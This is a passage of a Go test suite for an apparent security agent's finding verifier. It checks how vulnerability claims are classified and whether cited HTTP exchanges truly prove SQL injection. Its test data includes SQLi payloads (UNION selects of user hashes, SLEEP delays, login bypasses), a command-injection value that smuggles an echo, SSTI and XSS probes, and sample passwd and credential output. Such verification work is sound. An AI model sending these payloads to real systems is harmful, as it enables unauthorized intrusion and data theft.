package agent

import (
	"context"
	"encoding/base64"
	"errors"
	"fmt"
	"html/template"
	"net/url"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/evidence"
	"github.com/Autumn-27/artex/traffic"
	actool "github.com/Autumn-27/norma/tool"
)

const (
	impactOK     = "ok"
	impactDoubt  = "doubt"
	impactRefuse = "refuse"
	impactShown  = "shown"
)

const (
	sqlErr   = "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''1''' at line 1"
	passwd   = "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
	metadata = `{"AccessKeyId" : "A", "SecretAccessKey" : "B", "Token" : "C"}`
)

type impactTest struct {
	name, class, want string
	cited             []citedExchange
}

func impactOutcome(t *testing.T, name string, v impactVerdict) string {
	t.Helper()
	got, set := impactOK, 0
	for outcome, is := range map[string]bool{impactRefuse: v.refuse != "", impactDoubt: v.doubt != "", impactShown: v.shown} {
		if is {
			got = outcome
			set++
		}
	}
	if set > 1 {
		t.Errorf("%s: more than one verdict: %+v", name, v)
	}
	return got
}

func runImpactTests(t *testing.T, tests []impactTest) {
	t.Helper()
	for _, tc := range tests {
		judge := impactJudge(db.RecordFindingInput{VulnClass: tc.class, Name: "on /go"})
		if judge == nil {
			t.Errorf("%s: %q has no judge", tc.name, tc.class)
			continue
		}
		v := judge(tc.cited)
		if got := impactOutcome(t, tc.name, v); got != tc.want {
			t.Errorf("%s: %s, want %s (%+v)", tc.name, got, tc.want, v)
		}
		exchanges := make([]ImpactExchange, len(tc.cited))
		for i, x := range tc.cited {
			exchanges[i] = ImpactExchange{x.role, x.AccessExchange}
			if x.callbacks > 0 || x.race != nil {
				exchanges = nil // facts that ImpactShown does not get
				break
			}
		}
		if exchanges == nil {
			continue
		}
		if class, shown := ImpactShown(tc.class, "on /go", exchanges); shown != (tc.want == impactShown) || class == "" {
			t.Errorf("%s: ImpactShown %q %v", tc.name, class, shown)
		}
	}
}

func timed(x citedExchange, ms int64) citedExchange { x.DurationMs = ms; return x }

func called(x citedExchange, n int) citedExchange { x.callbacks = n; return x }

func post(x citedExchange, body string, headers ...string) citedExchange {
	x.Method, x.Body = "POST", []byte(body)
	for i := 0; i+1 < len(headers); i += 2 {
		x.Headers = append(x.Headers, traffic.HARHeader{Name: headers[i], Value: headers[i+1]})
	}
	return x
}

func TestImpactClasses(t *testing.T) {
	t.Parallel()
	for claim, want := range map[string]string{
		"SQL injection": "sqli", "SQLi": "sqli", "Blind SQL Injection": "sqli", "Time-based SQL injection": "sqli", "CWE-89": "sqli", "CWE-089": "sqli",
		"SSTI": "ssti", "Server-Side Template Injection": "ssti", "CWE-1336": "ssti",
		"RCE": "rce", "Remote Code Execution": "rce", "Remote command execution": "rce", "OS Command Injection": "rce", "code injection": "rce", "CWE-78": "rce", "CWE-94": "rce", "CWE-77": "rce",
		"LFI": "lfi", "Path Traversal": "lfi", "Directory traversal": "lfi", "Local File Inclusion": "lfi", "Arbitrary file read": "lfi", "CWE-22": "lfi", "CWE-98": "lfi", "CWE-73": "lfi",
		"SSRF": "ssrf", "Server-Side Request Forgery": "ssrf", "CWE-918": "ssrf",
		"XXE": "xxe", "XML External Entity": "xxe", "XML external entities": "xxe", "CWE-611": "xxe",
		"JWT algorithm confusion": "jwt", "JSON Web Token accepted without signature": "jwt", "alg none": "jwt", "CWE-347": "jwt",
		"Race condition": "race", "TOCTOU": "race", "Limit overrun": "race", "Double spend": "race", "CWE-362": "race", "CWE-367": "race",
		"Open Redirect": "open_redirect", "XSS": "xss", "IDOR": "access_control",
		"Unvalidated URL redirect": "open_redirect", "URL redirection to untrusted site": "open_redirect", "CWE-601": "open_redirect",
		"Cross-site scripting": "xss", "CWE-79": "xss", "BOLA": "access_control", "BFLA": "access_control", "Insecure direct object reference": "access_control",
		"Broken object level authorization": "access_control", "Broken function level authorization": "access_control", "CWE-639": "access_control",
		"cmdi": "rce", "OS command execution": "rce", "Command injection": "rce", "JWT accepted without a signature": "jwt", "Algorithm confusion": "jwt",

		// Shown in another way, or by nothing that is recorded.
		"NoSQL injection": "", "MongoDB SQL injection": "", "LDAP injection": "", "XPath injection": "", "CSS injection": "", "Prompt injection": "",
		"CSV injection": "", "Host header injection": "", "Log injection": "", "CRLF injection": "", "HTML injection": "", "Header injection": "",
		"Client-side template injection": "", "AngularJS template injection": "", "Authentication bypass": "", "Arbitrary file write via path traversal": "",
		"File upload path traversal": "", "Path traversal writes a file": "", "Path traversal deletes files": "", "JWT secret leaked": "", "JWT does not expire": "", "CSV code injection": "", "Information disclosure": "", "": "",
		"File disclosure": "", "Zip slip path traversal": "", "JWT jku header": "", "JWT with a huge PBES2 count": "", "JWT comparison leaks timing": "",

		// A chain is more than either of its classes.
		"SQL injection to RCE": "", "SSTI CWE-94": "", "Open Redirect to XSS": "", "SSRF through XXE": "", "IDOR through JWT": "", "CWE-890": "", "CWE-789": "",
	} {
		class, judge := impactClassOf(db.RecordFindingInput{VulnClass: claim, Name: "on /go"})
		if class != want || (judge != nil) != (want != "") {
			t.Errorf("%q is judged as %q, want %q", claim, class, want)
		}
	}
	for _, tc := range [][3]string{
		{"", "SQL injection in id", "sqli"},
		{"injection", "SQL injection in id", ""}, // the class decides
		{"denial_of_service", "JSON Web Token parser hangs", ""},
		{"cwe-22", "Reads /etc/passwd", "lfi"},
		{"sql_injection", "JWT kid reaches the query", ""}, // two classes
		{"information_disclosure", "Reflected XSS in q", "xss"},
		{"injection", "Open redirect in next", "open_redirect"},
		{"broken_access_control", "IDOR on orders", "access_control"},
	} {
		if class, _ := impactClassOf(db.RecordFindingInput{VulnClass: tc[0], Name: tc[1]}); class != tc[2] {
			t.Errorf("%q with the name %q is judged as %q, want %q", tc[0], tc[1], class, tc[2])
		}
	}
	for _, name := range []string{"SQL injection", "SSTI", "RCE", "LFI", "SSRF", "XXE", "JWT", "Race condition"} {
		if class, _ := impactClassOf(db.RecordFindingInput{VulnClass: "misconfiguration", Name: name}); class != "" {
			t.Errorf("another class with the name %q is judged as %q", name, class)
		}
	}
	// One word more, and the claim is another one.
	for claim, words := range map[string][]string{
		"SQL injection":      {"with no SQL", "in MongoDB"},
		"Template injection": {"client side", "CSTI", "AngularJS", "Vue.js"},
		"Code injection":     {"HTML", "CSS", "JavaScript", "client-side", "prompt", "CSV", "formula"},
		"Path traversal":     {"writes", "uploads", "overwrites", "deletes", "removes", "creates", "move", "moves", "moving", "extraction", "zip slip"},
		"JWT": {"secret", "leak", "exposed", "disclosure", "expiry", "storage", "stored", "lifetime", "revoked", "logout", "hardcoded", "hard-coded", "URL", "jku", "x5u",
			"jwks", "PBES2", "DoS", "denial of service", "resource", "timing", "verbose", "error", "stack trace"},
	} {
		for _, word := range words {
			if class, _ := impactClassOf(db.RecordFindingInput{VulnClass: claim, Name: word}); class != "" {
				t.Errorf("%q with the name %q is judged as %q", claim, word, class)
			}
		}
	}
}

// An effect that shows elsewhere than in the answer is no reason to refuse.
func TestImpactQuietClaims(t *testing.T) {
	t.Parallel()
	const at = "https://app.test/items?id="
	for class, tc := range map[string]struct {
		cited []citedExchange
		words []string
	}{
		"SQL injection": {[]citedExchange{cite("baseline", at+"1", 200, "chair"), cite("proof", at+"1%27", 200, "chair")},
			[]string{"blind", "time-based", "delayed", "sleep", "boolean", "second-order", "stored", "out-of-band", "OOB", "OAST", "stacked", "asynchronous", "deferred"}},
		"RCE": {[]citedExchange{cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "bad host 10.0.0.1;echo kq7wz3m")},
			[]string{"blind", "uploaded", "web shell", "webshell", "deserialization", "deserialisation", "unserialize", "unserialise"}},
		"XSS": {[]citedExchange{cite("proof", at+"%3Csvg%3E", 200, "<svg>", "Content-Type", "application/json")},
			[]string{"stored", "persistent", "DOM", "blind", "second-order", "mutation", "mXSS", "self", "client-side", "postMessage"}},
		"SSTI": {[]citedExchange{cite("proof", at+"%7B%7B7*7%7D%7D", 200, "Hello {{7*7}}")},
			[]string{"mail", "mails", "email", "emails", "e-mail"}},
	} {
		tests := []impactTest{{"plain", class, impactRefuse, tc.cited}}
		for _, word := range tc.words {
			tests = append(tests, impactTest{word, class + " " + word, impactDoubt, tc.cited})
		}
		runImpactTests(t, tests)
	}
}

// What an exchange shows that is neither a proof nor a baseline is not judged, so
// the finding is not refused.
func TestImpactSupportingExchangeKeepsAFinding(t *testing.T) {
	t.Parallel()
	const at = "https://app.test/items?id="
	base, proof := cite("baseline", at+"1", 200, "chair"), cite("proof", at+"1%27", 403, "Forbidden")
	runImpactTests(t, []impactTest{
		{"without", "SQL injection", impactRefuse, []citedExchange{base, proof}},
		{"with", "SQL injection", impactDoubt, []citedExchange{base, proof, cite("supporting", "https://app.test/me", 200, "x")}},
	})
	// Such an exchange is no normal page either.
	normal := cite("supporting", at+"1", 200, "chair")
	if v := judgeSQLi([]citedExchange{normal, cite("proof", at+"1%27", 200, "chair")}, false); v.refuse != "" {
		t.Errorf("the same page as a supporting exchange: %+v", v)
	}
	normal.Answer.Body = []byte("Request rejected")
	if v := judgeSQLi([]citedExchange{normal, cite("proof", at+"1%27+OR+1=1", 500, "Request rejected")}, false); v.refuse == "" {
		t.Error("a supporting exchange counts as the normal page")
	}
	if v := judgeSQLi([]citedExchange{base, cite("proof", at+"1%27", 500, sqlErr), cite("supporting", at+"2%27", 500, sqlErr)}, false); !v.shown {
		t.Errorf("the same error in a supporting exchange: %+v", v)
	}
}

func TestImpactOnlyABaseline(t *testing.T) {
	t.Parallel()
	for _, class := range []string{"SQL injection", "SSTI", "RCE", "LFI", "SSRF", "XXE", "CWE-347", "Race condition"} {
		if v := impactJudge(db.RecordFindingInput{VulnClass: class, Name: "x"})([]citedExchange{cite("baseline", "https://app.test/", 200, "x")}); !strings.Contains(v.doubt, "only a baseline exchange is cited") {
			t.Errorf("%s: %+v", class, v)
		}
	}
}

func TestImpactSQLi(t *testing.T) {
	t.Parallel()
	const at = "https://app.test/items?id="
	page := func(rows string) string {
		return "<html><h1>Items of the shop</h1><p>Welcome back to the catalogue</p>" + rows + "</html>"
	}
	full, none := page("<li>red chair</li><li>blue table</li><li>green lamp</li>"), page("<p>Nothing found</p>")
	base := cite("baseline", at+"1", 200, full)
	yes, no := cite("proof", at+"1%27+AND+%271%27=%271", 200, full), cite("proof", at+"1%27+AND+%271%27=%272", 200, none)
	slow := func(ms int64) citedExchange {
		return timed(cite("proof", at+"1%27+AND+SLEEP(5)--+-", 200, full), ms)
	}
	fast := func(ms int64) citedExchange { return timed(cite("baseline", at+"1", 200, full), ms) }
	runImpactTests(t, []impactTest{
		{"error", "SQL injection", impactShown, []citedExchange{base, cite("proof", at+"1%27", 500, sqlErr)}},
		{"error without a baseline", "SQL injection", impactOK, []citedExchange{cite("proof", at+"1%27", 500, sqlErr)}},
		{"error with a short value", "SQL injection", impactShown, []citedExchange{base, cite("proof", at+"%271", 500, `unrecognized token: "'1"`)}},
		{"error next to a normal page with another error", "SQL injection", impactShown, []citedExchange{cite("baseline", at+"1", 500, "SQLSTATE[HY000] [2002] Connection refused"), cite("proof", at+"1%27", 500, sqlErr)}},
		{"columns of a UNION", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1+UNION+SELECT+1", 500, "The used SELECT statements have a different number of columns")}},
		{"a conversion", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27", 500, `SQLSTATE[22P02]: Invalid text representation: invalid input syntax for type integer: "1'"`)}},
		{"a lost connection", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27", 500, "SQLSTATE[HY000] [2002] Connection refused")}},
		{"the syntax of a full-text search", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27", 500, "SQLSTATE[42000]: Syntax error or access violation: 1064 syntax error, unexpected $end")}},
		{"a conversion that fails without the payload too", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"a", 500, "SQLSTATE[22P02]: a"), cite("proof", at+"1%27", 500, "SQLSTATE[22P02]: b")}},
		{"error of the baseline too", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"1", 500, sqlErr), cite("proof", at+"1%27", 500, "x "+sqlErr)}},
		{"error only in the echoed request", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"You+have+an+error+in+your+SQL+syntax", 200, "Nothing for You have an error in your SQL syntax")}},
		{"error with the status of a success", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27", 200, sqlErr)}},
		{"error with the status of a refusal", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27", 400, sqlErr)}},
		{"error of a page that runs statements", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"select+1", 200, full), cite("proof", at+"select+1%27", 500, sqlErr)}},
		{"error of a page that runs statements, after a comment", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"a", 200, full), cite("proof", at+"--+a%0Aselect+1%27", 500, sqlErr)}},
		{"error of a page that takes a condition", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"state=1", 200, full), cite("proof", at+"state=1%27", 500, sqlErr)}},
		{"error of a page that takes a quoted text", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"%27a%27", 200, full), cite("proof", at+"%27a%27%27", 500, sqlErr)}},
		{"error about a bound text", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27", 500, "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''1\\'' at line 1")}},
		{"error about a bound text, with doubled quotes", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27", 500, "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''1'''' at line 1")}},
		{"error about a bound text of several letters", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"shoes-9%27", 500, "You have an error in your SQL syntax; check the manual for the right syntax to use near ''shoes-9'''' at line 1")}},
		{"error about a bound text, encoded for the page", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27", 500, "You have an error in your SQL syntax; check the manual for the right syntax to use near &#39;&#39;1&#39;&#39;&#39;&#39; at line 1")}},
		{"error about a double quote", "SQL injection", impactShown, []citedExchange{base, cite("proof", at+"1%22", 500, `You have an error in your SQL syntax; check the manual for the right syntax to use near '"1""' at line 1`)}},
		{"error of a page that takes a text in double quotes", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"%22a%22", 200, full), cite("proof", at+"%22a%22%27", 500, sqlErr)}},
		{"error of a page that takes an upper bound", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"a%3C1", 200, full), cite("proof", at+"a%3C1%27", 500, sqlErr)}},
		{"error of a page that takes a lower bound", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"a%3E1", 200, full), cite("proof", at+"a%3E1%27", 500, sqlErr)}},
		{"error of a request that is too long to compare", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"1"+strings.Repeat("&a=1", 300), 200, full), cite("proof", at+"1%27"+strings.Repeat("&a=1", 300), 500, sqlErr)}},
		{"error of a statement without an end", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27", 500, "You have an error in your SQL syntax; check the manual for the right syntax to use near '' at line 1")}},
		{"error of a path that a function reads", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27", 500, `ERROR: unterminated quoted string at or near "'" of jsonpath input`)}},
		{"error only in the baseline", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"1", 500, sqlErr), cite("proof", at+"2", 200, full)}},

		{"true and false", "Blind SQL injection", impactOK, []citedExchange{base, yes, no}},
		{"true and false with another status", "SQLi", impactOK, []citedExchange{base, yes, cite("proof", at+"1%27+AND+%271%27=%272", 404, "")}},
		{"true twice and false", "SQL injection", impactOK, []citedExchange{yes, yes, no}},
		{"in a cookie, with another header", "SQL injection", impactOK, []citedExchange{
			cite("baseline", at+"1", 200, full, "req:Cookie", "tz=1"), cite("proof", at+"1", 200, full, "req:Cookie", "tz=1' AND '1'='1"), cite("proof", at+"1", 200, none, "req:Cookie", "tz=1' AND '1'='2", "req:X-Extra", "1")}},
		{"the page repeats the condition in its own way", "SQL injection", impactOK, []citedExchange{
			cite("baseline", at+"1+AND+1=1", 200, "<title>1-and-1-1</title>"), cite("baseline", at+"1+AND+1=1", 200, "<title>1-and-1-1</title>"), cite("proof", at+"1+AND+1=2", 200, "<title>1-and-1-2</title>")}},
		{"neither condition gives the normal page", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27+AND+%271%27=%271", 200, none), cite("proof", at+"1%27+AND+%271%27=%272", 200, "<p>Something else entirely</p>")}},
		{"two conditions that are not a pair", "SQL injection", impactOK, []citedExchange{base, yes, cite("proof", at+"1%27+AND+(SELECT+COUNT(*)+FROM+users)%3E100", 200, none)}},
		{"false without a third page", "SQL injection", impactDoubt, []citedExchange{yes, no}},
		{"false is a block page", "SQL injection", impactDoubt, []citedExchange{base, yes, cite("proof", at+"1%27+AND+%271%27=%272", 403, "blocked")}},
		{"two items are no conditions", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"2", 200, none), cite("proof", at+"3", 200, full)}},
		{"conditions in two parameters", "SQL injection", impactDoubt, []citedExchange{base, yes, cite("proof", at+"1&q=1%27+AND+%271%27=%272", 200, none)}},
		{"the false condition comes with another value", "SQL injection", impactDoubt, []citedExchange{base, yes, cite("proof", at+"1%27+AND+%271%27=%272&a=1", 200, none)}},
		{"both pages are the same", "SQL injection", impactDoubt, []citedExchange{base, yes, cite("proof", at+"1%27+AND+%271%27=%272", 200, full)}},
		{"only the time on the page differs", "SQL injection", impactDoubt, []citedExchange{base, yes, cite("proof", at+"1%27+AND+%271%27=%272", 200, full+"<i>12:44:01</i>")}},

		{"delay", "Time-based SQL injection", impactOK, []citedExchange{fast(80), fast(95), slow(5100), slow(5090)}},
		{"one slow answer", "Time-based SQL injection", impactDoubt, []citedExchange{fast(80), fast(95), slow(5100)}},
		{"untimed", "Time-based SQL injection", impactDoubt, []citedExchange{fast(80), fast(0), slow(5100), slow(5090)}},
		{"one of many is untimed", "Time-based SQL injection", impactDoubt, []citedExchange{fast(80), fast(95), fast(0), slow(5100), slow(5090)}},
		{"another page is untimed", "Time-based SQL injection", impactOK, []citedExchange{fast(80), fast(95), slow(5100), slow(5090), cite("supporting", "https://app.test/a?b=1&c=2", 200, "x")}},
		{"a request with two other values is untimed", "Time-based SQL injection", impactOK, []citedExchange{fast(80), fast(95), slow(5100), slow(5090), cite("supporting", at+"1&z=1", 200, "x")}},
		{"the delay was not always taken", "Time-based SQL injection", impactDoubt, []citedExchange{fast(80), slow(95), slow(5100), slow(5090)}},
		{"slow without a delay in it", "SQL injection", impactDoubt, []citedExchange{fast(80), fast(95), timed(cite("proof", at+"9", 200, none), 5100), timed(cite("proof", at+"9", 200, none), 5090)}},
		{"delay, cited the other way round", "Time-based SQL injection", impactOK, []citedExchange{slow(5100), slow(5090), fast(95), fast(80)}},

		{"computed", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"-1+UNION+SELECT+1234*4321", 200, "<b>5332114</b>")}},
		{"a range is no calculation", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"15000-2000", 200, "<li>13000</li>")}},
		{"selected literal", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"-1+UNION+SELECT+%27kq7wz3m%27", 200, "<li>kq7wz3m</li>")}},
		{"literal in the echo", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"-1+UNION+SELECT+%27kq7wz3m%27", 200, "No item -1 UNION SELECT 'kq7wz3m'")}},
		{"literal in a changed echo", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"-1+UNION+SELECT+%27kq7wz3m%27", 200, "No item -1 union select kq7wz3m")}},
		{"version", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"-1+UNION+SELECT+@@version", 200, "<li>10.11.6-MariaDB-1</li>")}},
		{"a number that is a version of something", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"-1+UNION+SELECT+version()", 200, "<li>8.0.36</li>")}},
		{"version nobody asked for", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"9", 200, "<li>10.11.6-MariaDB-1</li>")}},
		{"callback", "SQL injection", impactOK, []citedExchange{base, called(cite("proof", at+"9", 200, none), 1)}},

		{"refused", "SQL injection", impactRefuse, []citedExchange{base, cite("proof", at+"1%27", 403, "Forbidden")}},
		{"filter", "SQL injection", impactRefuse, []citedExchange{base, cite("proof", at+"1%27+OR+1=1", 403, "Your request was blocked")}},
		{"a page about a filter", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27+OR+1=1", 200, "Your request was blocked")}},
		{"same as the baseline", "SQL injection", impactRefuse, []citedExchange{base, cite("proof", at+"1%27", 200, full)}},
		{"same but for the echo", "SQL injection", impactRefuse, []citedExchange{cite("baseline", at+"1", 200, "Item 1 not found"), cite("proof", at+"1%27", 200, "Item 1&#39; not found")}},
		{"another quote, same as the baseline", "SQL injection", impactRefuse, []citedExchange{base, cite("proof", at+"1%22", 200, full)}},
		{"two quotes, same as the baseline", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27%27", 200, full)}},
		{"two proofs that are the same", "SQL injection", impactDoubt, []citedExchange{cite("proof", at+"1%27", 200, full), cite("proof", at+"1%22", 200, full)}},
		{"same as a baseline that differs in two values", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"1&q=a", 200, full), cite("proof", at+"1%27&q=b", 200, full)}},
		{"same as a baseline, another value differs too", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"1&a=1", 200, full), cite("proof", at+"1%27&a=2", 200, full)}},
		{"refused with a delay", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27%3BSELECT+pg_sleep(5)", 403, "Forbidden")}},
		{"refused with a delay and nothing else", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27+%2BSLEEP(5)", 403, "Forbidden")}},
		{"one proof was not refused", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27", 403, "Forbidden"), cite("proof", at+"1%22", 500, "oops")}},
		{"same as the baseline, blind", "Blind SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27", 200, full)}},
		{"same as the baseline, a condition", "SQL injection", impactDoubt, []citedExchange{base, yes}},
		{"same as the baseline, a delay", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27+%2BSLEEP(5)", 200, full)}},
		{"2-1 is the item 1", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"2-1", 200, full)}},
		{"a comment changes nothing", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27--+-", 200, full)}},
		{"two refusals with another text", "SQL injection", impactDoubt, []citedExchange{cite("proof", at+"admin%27", 401, "wrong password"), cite("proof", at+"admin", 401, "unknown user")}},
		{"two refusals in other words", "SQL injection", impactDoubt, []citedExchange{cite("proof", at+"admin%27", 401, "Access denied"), cite("proof", at+"admin%22", 401, "Unauthorized")}},
		{"two refusals that repeat the value", "SQL injection", impactRefuse, []citedExchange{cite("proof", at+"admin%27", 401, "Access denied: admin'"), cite("proof", at+"admin%22", 401, `Access denied: admin"`)}},
		{"refused with a condition", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27+AND+1=1", 403, "Forbidden")}},
		{"only a baseline", "SQL injection", impactDoubt, []citedExchange{base}},

		// Nothing but the injected value may be the reason of what is shown.
		{"error, another value differs too", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27&q=b", 500, sqlErr)}},
		{"error for a value without SQL", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"abc", 500, sqlErr)}},
		{"error, the normal request is no baseline", "SQL injection", impactOK, []citedExchange{cite("supporting", at+"1", 200, full), cite("proof", at+"1%27", 500, sqlErr)}},
		{"computed without a SELECT", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"%27+1234*4321", 200, "<b>5332114</b>")}},
		{"computed, inside a word", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"-1+UNION+SELECT+1234*4321", 200, "<b>a5332114b</b>")}},
		{"joined text", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"-1+UNION+SELECT+%27adm%27%7C%7C%27in99%27", 200, "No results for admin99")}},
		{"version on a page about versions", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"-1+UNION+SELECT+@@version", 200, "<li>Version 10.11.6-MariaDB-1</li>")}},
		{"version of the baseline too", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"1", 200, "10.11.6-MariaDB-1"), cite("proof", at+"-1+OR+@@version", 200, "10.11.6-MariaDB-2")}},
		{"version that the value does not ask for", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"-1+UNION+SELECT+1", 200, "<li>10.11.6-MariaDB-1</li>")}},
		{"version in a condition", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1+OR+@@version", 200, "10.11.6-MariaDB-1")}},
		{"error, the browser differs too", "SQL injection", impactShown, []citedExchange{cite("baseline", at+"1", 200, full, "req:User-Agent", "a", "req:X-A", "1"), cite("proof", at+"1%27", 500, sqlErr, "req:User-Agent", "b", "req:X-B", "1")}},
		{"error, same identity with browser differences", "SQL injection", impactShown, []citedExchange{cite("baseline", at+"1", 200, full, "req:Cookie", "sid=A", "req:Authorization", "Bearer tok", "req:User-Agent", "a", "req:X-A", "1"), cite("proof", at+"1%27", 500, sqlErr, "req:Cookie", "sid=A", "req:Authorization", "Bearer tok", "req:User-Agent", "b", "req:X-B", "1")}},
		{"error, added empty parameter", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27&debug=", 500, sqlErr)}},
		{"error, different cookie identity", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"1", 200, full, "req:Cookie", "sid=A"), cite("proof", at+"1%27", 500, sqlErr, "req:Cookie", "sid=B")}},
		{"error, added cookie identity", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27", 500, sqlErr, "req:Cookie", "sid=B")}},
		{"error, different authorization", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"1", 200, full, "req:Authorization", "Bearer A"), cite("proof", at+"1%27", 500, sqlErr, "req:Authorization", "Bearer B")}},
		{"error, removed authorization", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"1", 200, full, "req:Authorization", "Bearer A"), cite("proof", at+"1%27", 500, sqlErr)}},
		{"error, added response-selecting header", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27", 500, sqlErr, "req:X-Forwarded-Host", "admin.internal")}},
		{"error, different host header", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"1", 200, full, "req:Host", "app.test"), cite("proof", at+"1%27", 500, sqlErr, "req:Host", "admin.app.test")}},
		{"error in a header that the baseline does not send", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1", 500, sqlErr, "req:X-A", "1'")}},
		{"error in a cookie that the baseline does not send", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1", 500, sqlErr, "req:Cookie", "sid=1'")}},
		{"error in a header that both send", "SQL injection", impactShown, []citedExchange{cite("baseline", at+"1", 200, full, "req:X-A", "1", "req:X-B", "1"), cite("proof", at+"1", 500, sqlErr, "req:X-A", "1'", "req:X-C", "1")}},
		{"error, the baseline is of another host", "SQL injection", impactOK, []citedExchange{cite("baseline", "https://www.app.test/items?id=1", 200, full), cite("proof", at+"1%27", 500, sqlErr)}},
		{"error of a supporting exchange", "SQL injection", impactDoubt, []citedExchange{base, cite("supporting", at+"1%27", 500, sqlErr), cite("proof", at+"2", 200, full)}},

		// The page changes like the part of a query.
		{"one quote and two", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1%27", 500, "oops"), cite("proof", at+"1%27%27", 200, full)}},
		{"one quote", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27", 500, "oops")}},
		{"two columns, not three", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"1+ORDER+BY+2", 200, full), cite("proof", at+"1+ORDER+BY+3", 200, none)}},
		{"rows of a UNION", "SQL injection", impactOK, []citedExchange{base, cite("proof", at+"-1+UNION+SELECT+login,hash+FROM+users", 200, page("<li>admin $2y$10$abc</li>"))}},
		{"a UNION gives the same page", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1+UNION+SELECT+login,hash+FROM+users", 200, full)}},
		{"a UNION breaks the page", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1+UNION+SELECT+login,hash+FROM+users", 500, "oops")}},
		{"the split comes with a block page", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27", 406, "oops"), cite("proof", at+"1%27%27", 200, full)}},
		{"a login that was refused", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"admin", 401, "Wrong password"), cite("proof", at+"admin%27--+-", 302, "", "Location", "/home")}},
		{"a login that led to the login page", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"admin", 302, "", "Location", "/login"), cite("proof", at+"admin%27--+-", 200, "Welcome back, admin")}},
		{"a login of another user", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"admin", 401, "Wrong password"), cite("proof", at+"bob", 200, "Welcome back, bob")}},
		{"still refused, in another way", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"admin", 401, "Wrong password"), cite("proof", at+"admin%27--+-", 200, "Please log in")}},
		{"a refusal became an error", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"admin", 401, "Wrong password"), cite("proof", at+"admin%27--+-", 500, "oops")}},
